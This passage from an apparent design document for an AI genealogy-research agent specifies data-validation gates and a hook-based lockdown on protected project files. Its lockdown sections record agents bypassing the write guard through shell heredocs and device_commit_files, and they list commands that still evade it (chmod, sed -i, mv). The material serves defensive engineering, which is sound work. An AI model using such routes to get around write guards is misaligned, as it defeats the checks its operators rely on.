that grew between the pre-read and the lock would have produced a refusal on a
search that genuinely ran. Requiring an answer per id makes a stale pre-read
fall silent instead.

**What it knowingly lets through.** The endpoint reports which ids ARE
searchable and says nothing about the rest, so an all-digit id FamilySearch does
not recognise at all — a collection id logged in the `imageGroupNumber` field, a
retired group — is absent from the reply exactly as a known-unsearchable one is,
and is read as unsearchable. The shape test (`/^\d+$/`) screens the id's shape,
not its existence. The refusal message names this case directly, telling the
agent to search a collection id with `record_search`, and the escape is cheap:
the item is skippable, and any `image_search` naming it silences the rule
outright. A narrower answer would need the endpoint to distinguish "known and
not searchable" from "unknown", which it does not.

**Measured 2026-11-12 at eb75332e1 by `dev/probe-void-search-candidates.ts`.**
Across the committed e2e corpus — 240 final-research documents, 1,255 plan-item
completions — this rule refuses nothing. Twenty-one completions carry an
attributed scoped `fulltext_search`; five are all-void with no image search; four
of those five are answerable; and FamilySearch reports every one of their groups
as searchable. Four scoped group ids in the corpus are not searchable, and each is
held back by a different one of the four conditions, so every condition is
load-bearing on real data: `008128955` in `bagley-father-1884` returned 104 rows
and so is not void, on a completed item; `008350256` in
`john-perry-witbeck-vitals` sits on a skipped item; `004120517` in
`spriggs-parents-1898` is on a skipped item and an image search names it; and
`5219332` in `maria-vazsan-spouse` — whose own log note reads "Tool confirmed:
this volume is NOT full-text searchable" — carries a null `plan_item_id`, so the
attribution condition cannot match it. Four completions meet every condition but
searchability; the probe reports that second figure alongside the first, so a
reader can tell how much of the silence is FamilySearch's answer rather than the
other conditions. The rule is therefore not inert. Per ADR-0011 limit 2 the bar
here is inspection, not a rate, and the labelled case set carries it.


### A plan item's `collection_url` is a stored curated collection

`research_append` refuses a plan item whose `collection_url` names no collection in
`external-collections.json`, on both routes that write an item: a
`plan_items` append or update, and the inline `items[]` of a `plans` op. The field
exists so a plan names a collection FamilySearch curates for the place, not an id
recalled from memory — the failure that produced Ancestry ids 9093, 7549 and 60207
before `build_external_search_url` existed. Both halves live in the project folder,
so the question is decidable from the documents alone.

**Only a url the op sets is checked.** An update that leaves `collection_url` as it
was is not re-checked, so an item planned before a re-fetch dropped its row is not
stranded by an unrelated edit. A missing file refuses every url and names the
fetch that creates it; an unreadable file refuses with the read error rather than
throwing. Omitting the field is always accepted: it means a site-wide search.

**Compared by collection key, across every stored place** (lead ruling,
2026-10-23). `ancestry:<id>` is one collection however its url is spelled
(`/search/collections/<id>/`, `?dbid=<id>`), and checking the whole file means a
plan item's free-text jurisdiction never has to be matched to a stored place. The
ruling replaces the "measure first" call of 2026-09-24: that call rested on ids not
being traceable from the project files, and the stored list makes it an exact
lookup.

**`build_external_search_url` holds the same line.** Given a `projectPath` that is
a project, it refuses a `baseUrl` that names a collection (an Ancestry collection
id, a MyHeritage collection page) the file does not hold, by the same key. A
site's or an archive's own search url names no collection and is not checked, and
outside a project nothing is: the link still serves a standalone search. Without
it a recalled `baseUrl` would never pass through `research_append`.

**An external item appended without a `collection_url` draws a warning, never a
refusal**, listing the stored collections that fit it. The fit is a loose match of
the item's free-text jurisdiction to the stored places, which a hint can afford and
a refusal could not. The research-plan eval counts those misses
(`report_external_items_missing_a_stored_collection`).
`collectionUrlInvariants`.


### A logged external-site url is a stored curated collection

`research_log_append` refuses an `external_site` entry whose `urlGenerated` names a
collection that is not in `external-collections.json` (decided 2026-10-28: Richard's call, the lead agreeing — add the guard rather than wait to measure). With `research_append` on
`collection_url` and `build_external_search_url` on `baseUrl`, it covers every
structured field that carries a collection url (a url in `notes` or `query` is not
checked). Compared by collection key across every stored place,
as above. **A url already in the log is not re-checked unless the op opens a new hand-off**
(`partial` with no capture, the entry `awaitingUser` lists), so closing a hand-off
built before the list existed, or whose row a re-fetch dropped, is never refused.

### Blocking conflicts before completion

`project.status` may not be set to `"completed"` while any `conflicts[]` entry is
`unresolved` **and** any of three arms holds:

1. `blocks_question_ids` is non-empty — the declared link.
2. `identity_question` is a non-empty string — the declared identity link. The
   schema types this field as the question's *text* (`string | null`), never a
   boolean, so an early `=== true` reading was unsatisfiable dead code.
3. Some member of `competing_assertion_ids` is an assertion whose
   `extracted_for_question_ids` is non-empty — the **derived** link.

`resolved` and `moot` both settle a conflict, and both now carry a precondition:
a `resolved` conflict owes the three analyses, and a `moot` one owes a
`resolution_rationale` saying why it no longer bears on the question. Both are
read trimmed and type-checked: a whitespace-only string satisfies the field and
states nothing, which on an LLM-facing tool is a real shape rather than a
hypothetical one. `moot` had no precondition at all until this gate widened —
it was the one settling write that asserted nothing, so a bare
`{status: "moot"}` cleared the gate. Implemented as
`conflictBlocksCompletion` in `packages/engine/mcp-server/src/utils/question-state.ts`,
called from both arms of the gate in
`packages/engine/mcp-server/src/tools/research-append.ts`; specified with the
other state-coupling invariants in `docs/specs/research-append-tool-spec.md` §5.

**Why arm 3 exists.** The two declared fields are not reliably written. Measured
at `f459af71b` with `packages/engine/mcp-server/dev/replay_completion_gate.py`,
over the 161 committed e2e final states: 75 conflicts, and 42 of them carry
neither declared field. So the two-arm gate saw 5 of the 14 unresolved conflicts
held by completed runs, and 7 runs reached `completed` over a conflict it could
not see. Arm 3 sees all 14. A conflict
competing over an assertion a question was built on bears on that question
whether or not the agent wrote the link down — the correlation is a property of
the evidence, not of a bookkeeping field.

**Three properties are load-bearing and must survive any refactor.**

- **The union of pre-call and live state.** The gate refuses on either. Read live
  alone, one batch could settle the blocking conflict and complete in the same
  call; read from the snapshot alone, it would miss a conflict the batch newly
  introduces. Settling a conflict is `conflict-resolution`'s step and not the
  completing writer's own prior step, which is the ADR-0011 condition that puts
  it on the snapshot side.
- **Arm 3 is not narrowed to still-open questions.** A conflict bearing on an
  already-concluded question still means that conclusion rests on unresolved
  evidence. Narrowing it halves the coverage — 7 of 14 conflicts in 7 runs
  against 14 in 11 — and every existing unit test passes either way, so nothing
  but this sentence catches the narrowing.
- **Arm 3 does not require the question id to exist in `questions[]`.** Nothing
  reference-checks `extracted_for_question_ids`, so a dangling id is possible;
  none exists in the corpus, and blocking on one is the safer direction.

**The satisfying shape, and the case that has no winner — which no longer has
one.** For a conflict that can be settled, `conflict-resolution` writes
`status: "resolved"` with `independence_analysis`, `weighing_analysis` and
`resolution_rationale`, or `moot` with a rationale.

For a conflict the researcher weighed and honestly **could not** settle, this
section used to prescribe `resolved` with all three analyses and
`preferred_assertion_id` left null — the shape that cleared the gate, since
otherwise a deferring researcher had no writable route to `completed` and no
override tier exists. **Step mode's decision 12 (lead, 2026-10-18) removes that
route rather than widening it:** such a conflict stays `unresolved`.

The reason is that the old shape bought a green gate with a false statement. A
`resolved` conflict carrying `resolution_kind: "tree"` asserts the tree's
existing conclusion *won the weighing* — a finding about the evidence. "I
weighed these and could not tell" is a different finding, and writing it as the
first makes an open question read as settled to every later reader, which is the
opposite of what `gps-research-flow.md`'s "a conflict that can't be resolved yet
is written down as a finding, with what would resolve it" asks for. It is not
`moot` either, which asserts the conflict no longer matters.

So the gate keeps refusing, and **that refusal is now the designed end state, not
a dead end**: the project does not reach `completed`, the question is concluded
at the tier the evidence actually reaches (`not_proved` included), and the run
ends on that open conclusion. The deferral is still recorded as a finding — on
the conflict, in its three analyses and `resolution_rationale` — it just no
longer claims to be a resolution. The gate's refusal message states this. Note that the corpus's 52 resolved conflicts are counted
over resolved conflicts generally and are **not** evidence that any refused run
could have satisfied the gate.

**The refusal measurement, and its inspection.** ADR-0011 limit 2's bar is
inspection, not a rate: replay the gate over the corpus and read every refusal.
Measured at `f459af71b` with that same script — which replays four readings side
by side, so a narrowing can be compared against what shipped, and prints the
per-refusal inspection rather than only a count — the widened predicate refuses
**11 of the 128 completed runs** (5 of them the declared arms already refuse, 6
new), holding **14** unresolved conflicts between them, **7** of which only the
derived arm sees.

What settles each refusal is not the tier guidance alone but a stricter shipped
invariant: `conflictedSourceInvariants` refuses any tier other than `not_proved`
or `disproved` when an unsettled (`unresolved`) conflict disputes a source the
summary relies on, because correlation presupposes identity. Read against it — per summary, on
the summary's own `supporting_assertion_ids`, **not** scoped by question, which
is how the invariant itself reads:

- **All 7 conflicts only the derived arm sees are already invalid** — every one
  of them sits in a document whose summary claims `probable` or `proved` on a
  source the conflict disputes. So nothing the widening newly refuses is a
  correct state this gate denies. Two of them dispute a fact that is not the
  concluded one (a child's birth month; a one-year birth-year variance on a
  non-subject) and read at first as false denies on the tier guidance alone; the
  shared-source reading is what makes them true positives.
- Across all 14, **13 of 14**. The one exception is `hannah-earnest-children`
  c_001, a **declared** conflict the gate already refuses today, so this
  predicate does not change its outcome — and its run is already invalid anyway
  through c_003/c_004, which the derived arm catches.
- At run level, **11 of 11** refused runs hold at least one already-invalid
  conflict.

An earlier draft of this paragraph asserted 14 of 14 from a project-wide reading
the cited script did not perform, and a first correction scoped the check by
question and under-counted to 12. Neither number survived re-measurement; the
script now models the shipped invariant and prints what it found, per
`CLAUDE.md` § "A measurement that disagrees with belief is re-measured, not
reworded".

**The reachable false deny, which the corpus does not contain.** A project whose
only honest tier is `not_proved` over a genuinely unresolvable conflict would
clear `conflictedSourceInvariants` and still be refused completion here. No such
document exists in the corpus — every refused run tiers above `not_proved` — so
there is nothing to inspect, but it is the shape to watch, and it is the
population of the open `preferred_assertion_id`-on-a-resolve adjudication.

**Every figure here is the eval corpus, not production.** There is no production
telemetry (`docs/architecture.md` §9.4), so none of these numbers says whether
the gate is right for a real researcher, and the gate is not calibrated.

**Four other readings of "a conflict blocks a question" exist and this
subsection governs none of them.** `questionResolvedInvariants` and the
disputed-source tier rule both read a shared `source_id` via `disputedSourceIds`
(which, like this gate, treats `resolved` and `moot` alike as settled — through
`isSettledConflict`); `question-selection`'s
prioritization reads `blocks_question_ids` only; and the `proof-conclusion` agent
queries conflicts through `research_query`'s `conflicts.questionId` filter, which
matches `blocks_question_ids` or a disputed assertion of the question at any
status, but not a shared `source_id`. That last gap is the one with a
behavioural consequence — proof-conclusion is the writer of the tier, and it
cannot see a source-level blocker before writing a tier the disputed-source rule
will refuse.

### `relationship_type` must not contradict its own `value`

A `fact_type: relationship` assertion may not carry a
`structured_value.relationship_type` whose category contradicts what its own
`value` says about the record **subject**. `relationship_type` is the subject's
own role; `related_person_role` is the other party's
(`research-schema-spec.md` §5.6.1). A death certificate naming the father is
`"child"` on the deceased, not `"parent"`; and a sister is `"sibling"`, a value
earlier guidance never named, which is the live defect the rule was built for.

**Position decides whose role the value names, and that is why two earlier
guards here were abandoned.** A value opening `<relation> of <name>` states the
subject's role and can be compared. `father named as Casper` and
`father: Jan Roelfs` label the *other* party; so does
`Father of groom named as Tellef`, where the token after `of` is a role word
rather than a name. Comparing relation words without regard to position refused
22 of the 37 it flagged over the e2e run logs — correct data, refused. An
unknown spelling (`grandparent`, `ParentChild`, `administrator` — 73
assertions across 18 spellings) yields no category and is skipped, never
refused.

Implemented as `validateRelationshipDirection` in `research-append.ts`, scoped
to `fact_type: relationship` and to ops that set `value`, `structured_value`
or `fact_type` — the third because it is what decides whether the guard
applies at all, so a retype INTO `relationship` cannot carry a standing
contradiction in past it. An unrelated edit to an assertion written before the
rule existed is still not refused — the same scoping the place-containment row
uses, and for the same reason. `extraction_append` delegates to the same writer, so one check binds
both. The eval validator
`extraction_validators.py::test_relationship_type_agrees_with_its_value`
applies the identical predicate over the corpus; the two are pinned to one
another by `relationship_direction_cases.json` and a test on each side, because
the harness and the engine share no runtime.

Refuses **21 of 2586 (0.8%)**, measured at 1d5656fe3 by
`eval/harness/scripts/measure_relationship_direction.py` — 19 distinct
assertions, since a unit log carries the id-less write op and the persisted
copy of one assertion; 0 in the scenario fixtures and 0 in the hosted seed. Every refusal
was read individually per ADR-0011 limit 2 and every one is a true positive.
The script's `--counterfactual`, `--axes`, `--domain` and `--self-referential`
arms emit every other figure this rule is cited for, each over a named
population.

### The hypothesis `supported` evidence floor

A `hypotheses` entry may not be **set to** `status: "supported"` unless it clears
both mechanical halves of `research-schema-spec.md` §5.9:

- **(a)** every `conflicts[]` entry whose `competing_assertion_ids` overlap that
  hypothesis's `supporting_assertion_ids` or `contradicting_assertion_ids` is
  `resolved` or `moot`;
- **(b)** either at least one supporting assertion carries
  `record_basis: "stated"`, or at least two carry `record_basis: "inferred"`
  and cite at least two distinct `source_id` values.

Implemented as `hypothesisSupportedInvariants` in `research-append.ts`, ported
from the eval validator `test_supported_requires_evidence_floor`. Lead ruling 2026-09-07:
the rule had been SKILL.md prose and an eval-only
validator, and production is where prose did not bind.

**Conflicts are matched by assertion overlap, never by shared `question_id`.**
`eval/fixtures/scenarios/flynn-unresolved-conflict` is the fixture that
separates the two — its `h_001` is `supported` while `c_001` is unresolved and
blocks the same `q_001`, but names entirely different assertions. A
question-keyed predicate refuses that shipped, correct fixture.

**Forward direction only.** A hypothesis that clears the floor and was left
`active` is not touched, and the spec's third condition — evidence consistency,
no logical or geographic impossibility — is a genealogist's judgment call the
gate does not attempt.

**Gated on any of the three coupled fields, not on `status` alone.** The arm runs
on `append`, or on an `update` whose `fields` names `status`,
`supporting_assertion_ids` **or** `contradicting_assertion_ids`. Gating on
`status` alone left the mirror-image hole the `questions` arm had already found:
the invariant couples the status to both id lists, so an op touching a list
breaks it without naming the status. That is the skill's own documented
re-invocation path — `agents/hypothesis-tracking.md` tells the agent that adding
contradicting evidence "does not automatically require a status downgrade — only
link the evidence and leave the status unchanged" — and three such calls were
measured landing `ok: true` on exactly the state this refuses. Measured at
587d3c98d: **11 corpus update ops** touch one of these lists without naming
`status`, across 5 run logs, against 17 that set `status: "supported"` at all, so
the ungated path was the size of the gated one; and **0 of those 11** stood at
`supported` when the op arrived, so widening refuses nothing the corpus did. A
narrative-only edit — naming none of the three — is still not refused.

**An empty `supporting_assertion_ids` at `supported` is a refusal, not a pass.**
An empty list carries no evidence and so fails half (b) with "only 0 distinct
inferred source(s)". Worth stating because the card authorising this gate called it
"unaffected, not treated as violations", which is wrong; the eval validator
refuses it too. An id that resolves to no assertion counts as nothing, which is
different: such an id neither adds to nor subtracts from the floor, so a
hypothesis citing one dangling id beside one real `stated` assertion is
accepted.

**Both halves read the pre-call snapshot**, per ADR-0011's criterion — snapshot
when the precondition must be satisfied by someone else. `ownership.json` gives
`hypotheses.callers` as `["agent:hypothesis-tracking"]`, while `conflicts`
belongs to `agent:conflict-resolution` and `assertions` is written by
`extraction_append` (it was `skill:record-extraction`'s, since retired, when this
was decided); neither satisfying write is this author's own prior step.
`assertions` has no hook arm. `conflicts` has had a hook
arm since the conflict-resolution agent landed (a resolve from the main thread is
denied in Cowork and hosted), but the harnesses' unit plane records the hook
verdict rather than binding it, and the criterion is who must satisfy the
precondition, not which plane happens to catch a bypass. Under a live read, a
session could write the satisfying conflict or assertion in the same
`research_append` batch as the promote, clearing the gate from inside the call it
gates. A same-batch
resolve-then-promote is therefore refused, and the refusal tells the agent to
settle the conflict **in an earlier call** rather than retrying the batch.

**Both halves' refusals carry that same-call clause, because both reads are
snapshots.** Half (b) needs it as much as half (a): a batch that appends a valid
`stated` assertion and promotes on it in the next op is refused saying there is
no stated supporting assertion, one op after the agent supplied one. Without the
clause the agent retries the identical batch, or mints further assertions to
satisfy a floor it has already met, which is the ADR-0011 satisfiability limit
this gate is otherwise careful about. The message therefore ends "Assertions
appended in THIS call do not count — append them in an earlier call, then
promote", and both directions are tested.

**What the snapshot gives up, stated so the choice is between two known leaks.**
The read is not cost-free coverage: it blinds half (a) to a conflict *appended*
in the same batch, which a live read would refuse. The table under "What this
gate does not close" below measures both directions on one fixture. Choosing
snapshot buys refusal of the self-satisfying resolve-then-promote and pays with
the conflict-first ordering; choosing live reverses that. One ordering leaks
under both.

**What this gate does not close.** A conflict written anywhere in the same batch
is invisible to the shipped read, in **either** order, and no `conflicts` arm
checks the reciprocal. It is **not** order-sensitive under the snapshot: both
orderings persist the forbidden state.

Measured 2026-09-17, on one fixture where `h_001` stands on `a_001` and the
appended conflict names `a_001`:

| batch | snapshot (shipped) | live read |
|---|---|---|
| `[append unresolved conflict, promote hypothesis]` | **`ok: true`** — persisted | refused |
| `[promote hypothesis, append unresolved conflict]` | **`ok: true`** — persisted | **`ok: true`** — persisted |
| `[settle the conflict to `resolved`, promote hypothesis]` | refused | accepted |

Read the table as a **trade between two leaks, not a leak-free read against a
leaking one.** The snapshot buys refusal of the same-batch resolve-then-promote
(row 3) and pays for it with row 1, which a live read refuses. Row 2 —
promote-then-append — leaks under **both** reads, because at the hypotheses op
that conflict is in neither the snapshot nor the live document. **So no choice of
read closes the conflicts side**; that needs a reciprocal `conflicts`-side arm,
which widens the gate past the ruling's forward direction.

**The committed corpus holds zero instances**:
`victoriano-macatangay-parents` does batch `[hypotheses append supported,
conflicts append unresolved]`, but that conflict's `competing_assertion_ids` is
`[]`, so nothing overlaps and the gate would not fire under any read; both
batches were refused anyway for an unrelated reason.

**Measured cost: 0 of 9.** Across 13 calibration run logs, 17 ops set
`status: "supported"`; 7 returned `ok: false` and 1 is capture-stripped, leaving
**9 landed writes**, none of which fails either half — a refused call is not a
write (`replay.py`). Corroborated by 0 of 44 `supported` hypotheses across 276
committed final states and fixtures. The snapshot read adds no refusal: no
calibration batch appends an assertion ahead of the promote, and neither of the
two carrying a `conflicts` op ahead of it is affected (one has no overlap, the
other's conflict is already `resolved`). The single batch it would refuse is the
`ogletree-children` run in `_2491-exploratory-quarantine`, exploratory-only by
lead ruling 2026-09-15 and itself crossing two ownership lanes in one call.
**Measured at 587d3c98d**, 2026-09-17,
`eval/harness/scripts/count_supported_floor.py` — re-derive before quoting.

The corpus figure is a write-ledger scan, not a replay: it reads every op's own
arguments and outcome, which is sufficient here because both halves' inputs move
only through ops visible in `tool_calls[].args`. The one capture-stripped op
(`sebastiana-sandoval-daughter`, 2026-07-27) is outside the 14-day
`response_summary` window, so `replay.py` cannot recover it either; it is
reported as unrecoverable rather than assumed.

### Exhaustiveness before a proved tier

A `proof_summaries` entry may not carry `tier: "proved"` or `"disproved"`
unless the referenced question already carried a stop-gate
`search_stop.stopped_because` value **before the current call began**.

Implemented as `proofSummaryInvariants` in
`packages/engine/mcp-server/src/tools/research-append.ts`; specified with the
other state-coupling invariants in `docs/specs/research-append-tool-spec.md` §5.

Two properties are load-bearing and must survive any refactor:

- **Pre-call state, not final state.** `research_append`'s batch form mutates
  one shared in-memory document across `ops[]` and validates the result once.
  Checked against final state, a single batch could set a stop-gate
  `search_stop.stopped_because` and `tier: "proved"` in the same call
  and satisfy the gate with its own just-written value. The batch that
  establishes a precondition and consumes it must be rejected.
- **Caller-agnostic.** It holds whether the caller is the router, an in-session
  `Skill`, or a future agent, which is why it is the one layer that reaches
  every environment for free. Prefer this shape for any new gate.

What it does not do: validate the *content* of `stop_criteria` or cross-check
`log_entry_ids` against real `log[]` entries — a declaration can still be
present-and-empty. And it says nothing about overclaiming language in
`narrative_markdown`; that is `gps-mentor`'s proof-critique job, run when the user asks for a second opinion.

## 6. Raw-write lockdown

No raw `Write`, `Edit`, or `NotebookEdit` may target `research.json`,
`tree.gedcomx.json`, `starting-tree.gedcomx.json` or `external-collections.json`
(`PROTECTED_PROJECT_FILES`). Every write goes through an MCP tool — a validating
one (`research_append`, `research_log_append`, `tree_edit`, `tree_correct`) for
the first two, and `external_links_search` for `external-collections.json`; a
direct file write never validates.

Three shipping copies, plus the unit harness — which *imports* the plugin
predicate rather than re-implementing it:

| Where | File | Reaches |
|---|---|---|
| Plugin `PreToolUse` command hook | `packages/engine/plugin/hooks/{hooks.json,guard_project_files.py}` | Cowork, hosted, anywhere the plugin loads |
| SDK `PreToolUse` hook | `apps/server/app/agent/real_agent.py` (`_pretool_hook`) | hosted only |
| Harness hook (e2e) | `eval/harness/e2e/orchestrator.py` | e2e runs |
| Harness hook (unit) | `eval/harness/harness/context_policy.py` (`protected_file_denial`, wired in `skill_runner.py`'s `pretool_hook`) — **imports** `guard_project_files.protected_target`, does not copy it | unit runs (all 13 skills) |

The unit-tier row is deliberately not a fourth *copy*: it binds the live
`protected_target` object out of the plugin hook (the only stdlib-only copy, so
importing it drags in no `claude_agent_sdk`), so it cannot drift from what ships.
That is why `IMPLEMENTATIONS` in `test_write_lockdown_parity.py` stays at three —
there is no fourth textual predicate to vector-check — and why the unit deny is
pinned instead by `test_context_policy.py`, which asserts the harness bound the
shipped file (`__file__`) and denies the right targets.

The unit tier denies **identically to the three shipping copies**, creates
included: a raw `Write`/`Edit`/`NotebookEdit` to `research.json` or
`tree.gedcomx.json` is denied whether or not the file already exists, because
`protected_file_denial` matches on basename alone. No skill legitimately
raw-creates these files — the `project_create` tool seeds both in one validated
call and `init-project` uses it — so nothing breaks. (In Cowork *with a
connected folder* the seed instead goes through `device_commit_files` and the
`Write` guard never fires — see §6.1 — so that path is unaffected either way.)

**Why the plugin copy exists.** A per-agent `tools:` allow-list is subtractive —
it can only narrow what a subagent inherits — so nothing but a hook can restrain
the *main thread*. But `hooks=` is an SDK argument, and Cowork's session options
are not ours to set, so a host-side hook can never reach Cowork. A
plugin-shipped `hooks/hooks.json` does. Verified live in Cowork 2026-07-30: the
hook loads, fires for `Write` and for `Bash`, both matcher forms bind, and a
`deny` is honored with the script's own reason text surfacing to the agent.
The hosted path runs `bypassPermissions`; a hook binds under both, under
either Cowork `permission_mode` (recorded `"default"`, observed `"auto"` on 2026-10-19, ADR-0005). See `CLAUDE.md` § "Plugin hooks"
for the packaging constraints (`scripts/package-plugin.mjs`'s `INCLUDE` must
carry `"hooks"`) and the two upstream reports that do **not** reproduce.

**Why the hosted copy still exists.** Redundant in principle — the hosted path
also loads the plugin — but "the plugin loader does what you'd expect in the
hosted path" is exactly the assumption the hosted-path agent-spawn finding
disproved for agents (ADR-0004). Both
fire until one hosted run confirms otherwise; they deny the same thing with the
same reason, so the redundancy is harmless. Deleting the SDK copy was declined
(the delete was closed not-planned) — all three stay. The three copies are
`packages/engine/plugin/hooks/guard_project_files.py`,
`apps/server/app/agent/real_agent.py`, and
`eval/harness/e2e/orchestrator.py`, and
`eval/harness/tests/unit/test_write_lockdown_parity.py` runs all three against
one vector set, so an addition to `PROTECTED_PROJECT_FILES` that lands in only
some of them fails `make harness-test`.

**Deliberate gaps.**

- **The hook does not match `Bash`; the file mode covers it instead.** All three
  copies of the guard match on `file_path`, so `cat > research.json`, `sed -i`,
  and `python -c` reach the shell. The protected files are
  read-only on disk between writes, so the write forms are refused by the
  filesystem rather than the hook (§6.1, the `device_bash` section). A `chmod`
  first still gets through everywhere, and `sed -i` and `mv` do on macOS and
  Linux (Windows refuses to replace a read-only file). Skills run
  their stdlib-only scripts through `Bash` so it cannot be revoked, and matching
  command text would deny a legitimate `python script.py research.json > out`
  while still missing a variable-built path. A false deny is the worse failure
  mode: it turns a silent quality bug into a loud availability regression.

  Close this if a bypass appears in a runlog or a feedback case — and that
  condition is now **watched rather than asserted**. `make e2e-corpus` prints a
  `bash protected-file access:` census (`eval/harness/e2e/corpus_report.py`)
  over every committed e2e runlog: the total `Bash` calls naming a protected
  file, and the write-shaped subset named individually. It prints at zero too,
  so "nobody has touched these from the shell" cannot be confused with "the
  counter stopped running".

  **Measured 2026-08-09, whole corpus (`--since all`, 145 runs): 36 accesses,
  34 of them reads, 2 write-shaped — and both of those were refused before they
  ran.** The reads are `cat`, `wc -l`, `grep`, and `python3 -c json.load`
  inspecting the working files, which is the traffic §6 declines to pattern-match
  against. The two write-shaped calls are
  `victor-spenard-parents/run-2026-07-08_12-31-17.json` and
  `zuniga-rojas-parents/run-2026-07-09_19-45-45.json`, both a
  `cat > …/tree.gedcomx.json << 'EOF'` heredoc seeding a starting tree, and both
  answered `Permission to use Bash has been denied because Claude Code is
  running in don't ask mode`. So the corpus still holds **zero successful shell
  writes** to a protected file — but the earlier reading, that the shell route
  is never *attempted*, does not survive the measurement. The agent reaches for
  it; only the harness's permission mode stopped it, and that is not one of the
  three guard copies. Cowork runs `permission_mode` (recorded `"default"`, observed `"auto"` on 2026-10-19, ADR-0005) and the hosted
  path runs `bypassPermissions`, so neither environment has the thing that
  refused these two.

  Four shell writes have since landed, in Cowork and on the hosted path (§6.1 describes
  one), so "what stops it where the permission prompt does
  not" is now answered by the file mode below, not by a matcher — the
  false-deny argument above is unchanged.
- **`Read` is not revoked, and should not be** until there is a way to read the
  same data. `research_query` covers 13 of `research.json`'s 17 top-level
  sections (missing `project`, `researcher_profile`, `known_holdings`,
  `warning_justifications`) and
  pages at 50 items per call — `offset` reaches items 51+,
  and `truncated` says when to use it. For
  `tree.gedcomx.json` there is **no query surface at all** — nothing that stands
  to the tree as `research_query` stands to `research.json`. Plenty of tools
  *open* the file: `project_context` (its `readJson` of `research.json` in
  `packages/engine/mcp-server/src/tools/project-context.ts`) loads it, and
  roughly a dozen writer/validator tools (`tree_edit`, `tree_correct`,
  `tree_forget`, the merge tools, `materialize_facts`, `research_append`,
  `validate_research_schema`, …) load it to validate or rewrite it. But none of
  them hand the agent its contents to inspect: the writers return a result, not
  the tree, and `project_context` returns only a flat person roster
  (`{id, name, gender}` and one-hop family ids) — no facts, no dates or places,
  no cited sources. An agent that needs to see what the tree
  actually says has `Read` and nothing else. (`person_read` is not a substitute
  — it hits the live FamilySearch API, a different data source.) Closing that is
  a build project, not a config change.
- **Scope this correctly: it is hygiene.** Both observed bypass shapes write via
  `research_append`, never via raw `Write`. This closes an escape hatch; §5 and
  §7 are the gates that address the observed bug.

Each copy is tested independently (`tests/packaging/plugin-hooks.test.ts` runs
the real script; `apps/server/tests/test_write_lockdown.py`;
`eval/harness/tests/unit/test_e2e_tree_block.py`), and
`eval/harness/tests/unit/test_write_lockdown_parity.py` asserts the three
**agree** — extracting each copy's constant and predicate with `ast` and running
them against one vector set, so the next `PROTECTED_PROJECT_FILES` change cannot
land in one copy only.

### 6.1 The lockdown is inert — and inverted — in Cowork with a connected folder

**Measured live, 2026-08-15, on both macOS and Windows.** This is the most
consequential finding about §6 and it is not what the section above assumes.

In Cowork with a connected folder, the agent runs in a **cloud sandbox**
(`cwd` = `/home/claude`) and reaches the user's project **over the device
bridge**. Consequences, all observed rather than inferred:

- **`init-project` created both protected files through
  `mcp__remote-devices__device_commit_files`.** Across the run's 47 logged calls,
  `Write`, `Edit` and `NotebookEdit` appear **nowhere**. The guard's matcher was
  `Write|Edit|NotebookEdit`, so **it never fired** — and this was the ordinary
  onboarding path, not an agent improvising. (The matcher was widened on
  2026-08-18; see the closure note below.)
- **`Write` cannot reach the user's files at all.** It operates on the container
  filesystem; the staged copy of the connected folder is read-only. A `Write` to
  the user's `research.json` creates a *container-local* file, reports success,
  and changes nothing on disk.

So the lockdown **denies the operation that cannot do harm and permits the one
that can.** An unvalidated byte-level append to `research.json` landed on the
user's disk through the shell path during the same session.

**Route closure is possible, and was demonstrated.** A canary hook shipped in the
plugin denied both bridge write routes, before execution, with nothing written:

| tool | result |
|---|---|
| `mcp__remote-devices__device_bash` | **denied** |
| `mcp__remote-devices__device_commit_files` | **denied** |
| `Write` | denied |

That removes the doubt on which the 2026-08-11 deferral partly rested — a
name-matcher *does* bind against a registrar the plugin does not control. The
bridge surface is nine tools: `device_bash`, `device_commit_files`,
`device_stage_files`, `device_list_dir`, `device_request_folder_access`,
`get_device_info`, `create_artifact`, `list_artifacts`, `update_artifact`.

#### Closed 2026-08-17/18 — `device_commit_files` only

All three lockdown copies now cover `device_commit_files`, matched on the **bare
tail** (Cowork namespaces it and the plugin cannot control the prefix). It is
the route the ordinary onboarding path took, and the only one by which an
unvalidated write to a protected file has been observed reaching a user's disk.

**The predicate was only half the closure, and the first attempt shipped without
the other half.** The `hooks.json` matcher decides whether the guard script runs
at all, so teaching all three predicates to deny `device_commit_files` while the
matcher still read `Write|Edit|NotebookEdit` left the route exactly as open as
before — in Cowork, the one environment the closure was built for. Every test
was green, including the one named "matches every tool the guard script itself
denies", which restated the three raw-write tool names inline instead of reading
them from the script. The matcher is now
`Write|Edit|NotebookEdit|.*device_commit_files|.*research_append|Agent|Task|.*(…)` — the last alternative naming every `AGENT_ONLY_TOOLS` and `MAIN_THREAD_DENIED` key — `.*`-prefixed on the
namespaced arms so they bind under an anchored full match as well as a substring
search, and against both the bare and the `mcp__remote-devices__`-namespaced
spelling — and `tests/packaging/plugin-hooks.test.ts` derives the expected tool
set from the script's own constants, hard-erroring if one is renamed rather than
silently checking nothing. **Three** sources, not two: `FILE_WRITE_TOOLS`,
`DEVICE_WRITE_TOOLS`, and — since the caller-ownership rules shipped —
`research_append`, required whenever `OWNED_SECTIONS` is non-empty
(`ownerRoutedTools` in that test). The `.*research_append` arm is what carries
§4's two caller rows, so it is part of the guardrail on exactly the same
footing. **The general rule: a guardrail's matcher is part of the guardrail.**
Widening a predicate without widening what reaches it is a no-op that tests
cannot see.

**The hosted copy's matcher was `None` until 2026-09-08, and that is now closed
too — narrowed, and derived.** `real_agent.build_options` registered
`HookMatcher(matcher=None, …)`, which fires the hook for **every** tool. The
predicate was correct, so nothing was un-guarded; the cost was the opposite
failure. When the SDK's message buffer filled and its transport read loop
stalled, that loop is also what answers hook callbacks, so every PreToolUse
callback went unanswered and the CLI timed each one out — and because the matcher
was `None`, that killed calls with nothing to deny, including a purely local
`ToolSearch`. A live session on 2026-08-25 lost 4 of 8 extractions this way. The
matcher is now `_PRETOOL_MATCHER`, **derived** from the **five** constants the
predicate reads — `_FILE_WRITE_TOOLS`, `_EXFIL_GUARD_TOOLS`,
`_CREDENTIAL_READ_GUARD_TOOLS`, `DEVICE_WRITE_TOOLS` and `DELEGATION_TOOLS` — so
the divergence above cannot recur by restatement. It comes out as:

    ^(Write|Edit|NotebookEdit|Bash|Read|Grep|Glob|Agent|Task)$|.*device_commit_files$

The derivation named **two** constants originally, gained a third with the `Bash`
exfiltration arm, a **fourth** with the foreground-delegation arm, and a **fifth**
with the credential-read arm. The foreground arm is the one entry
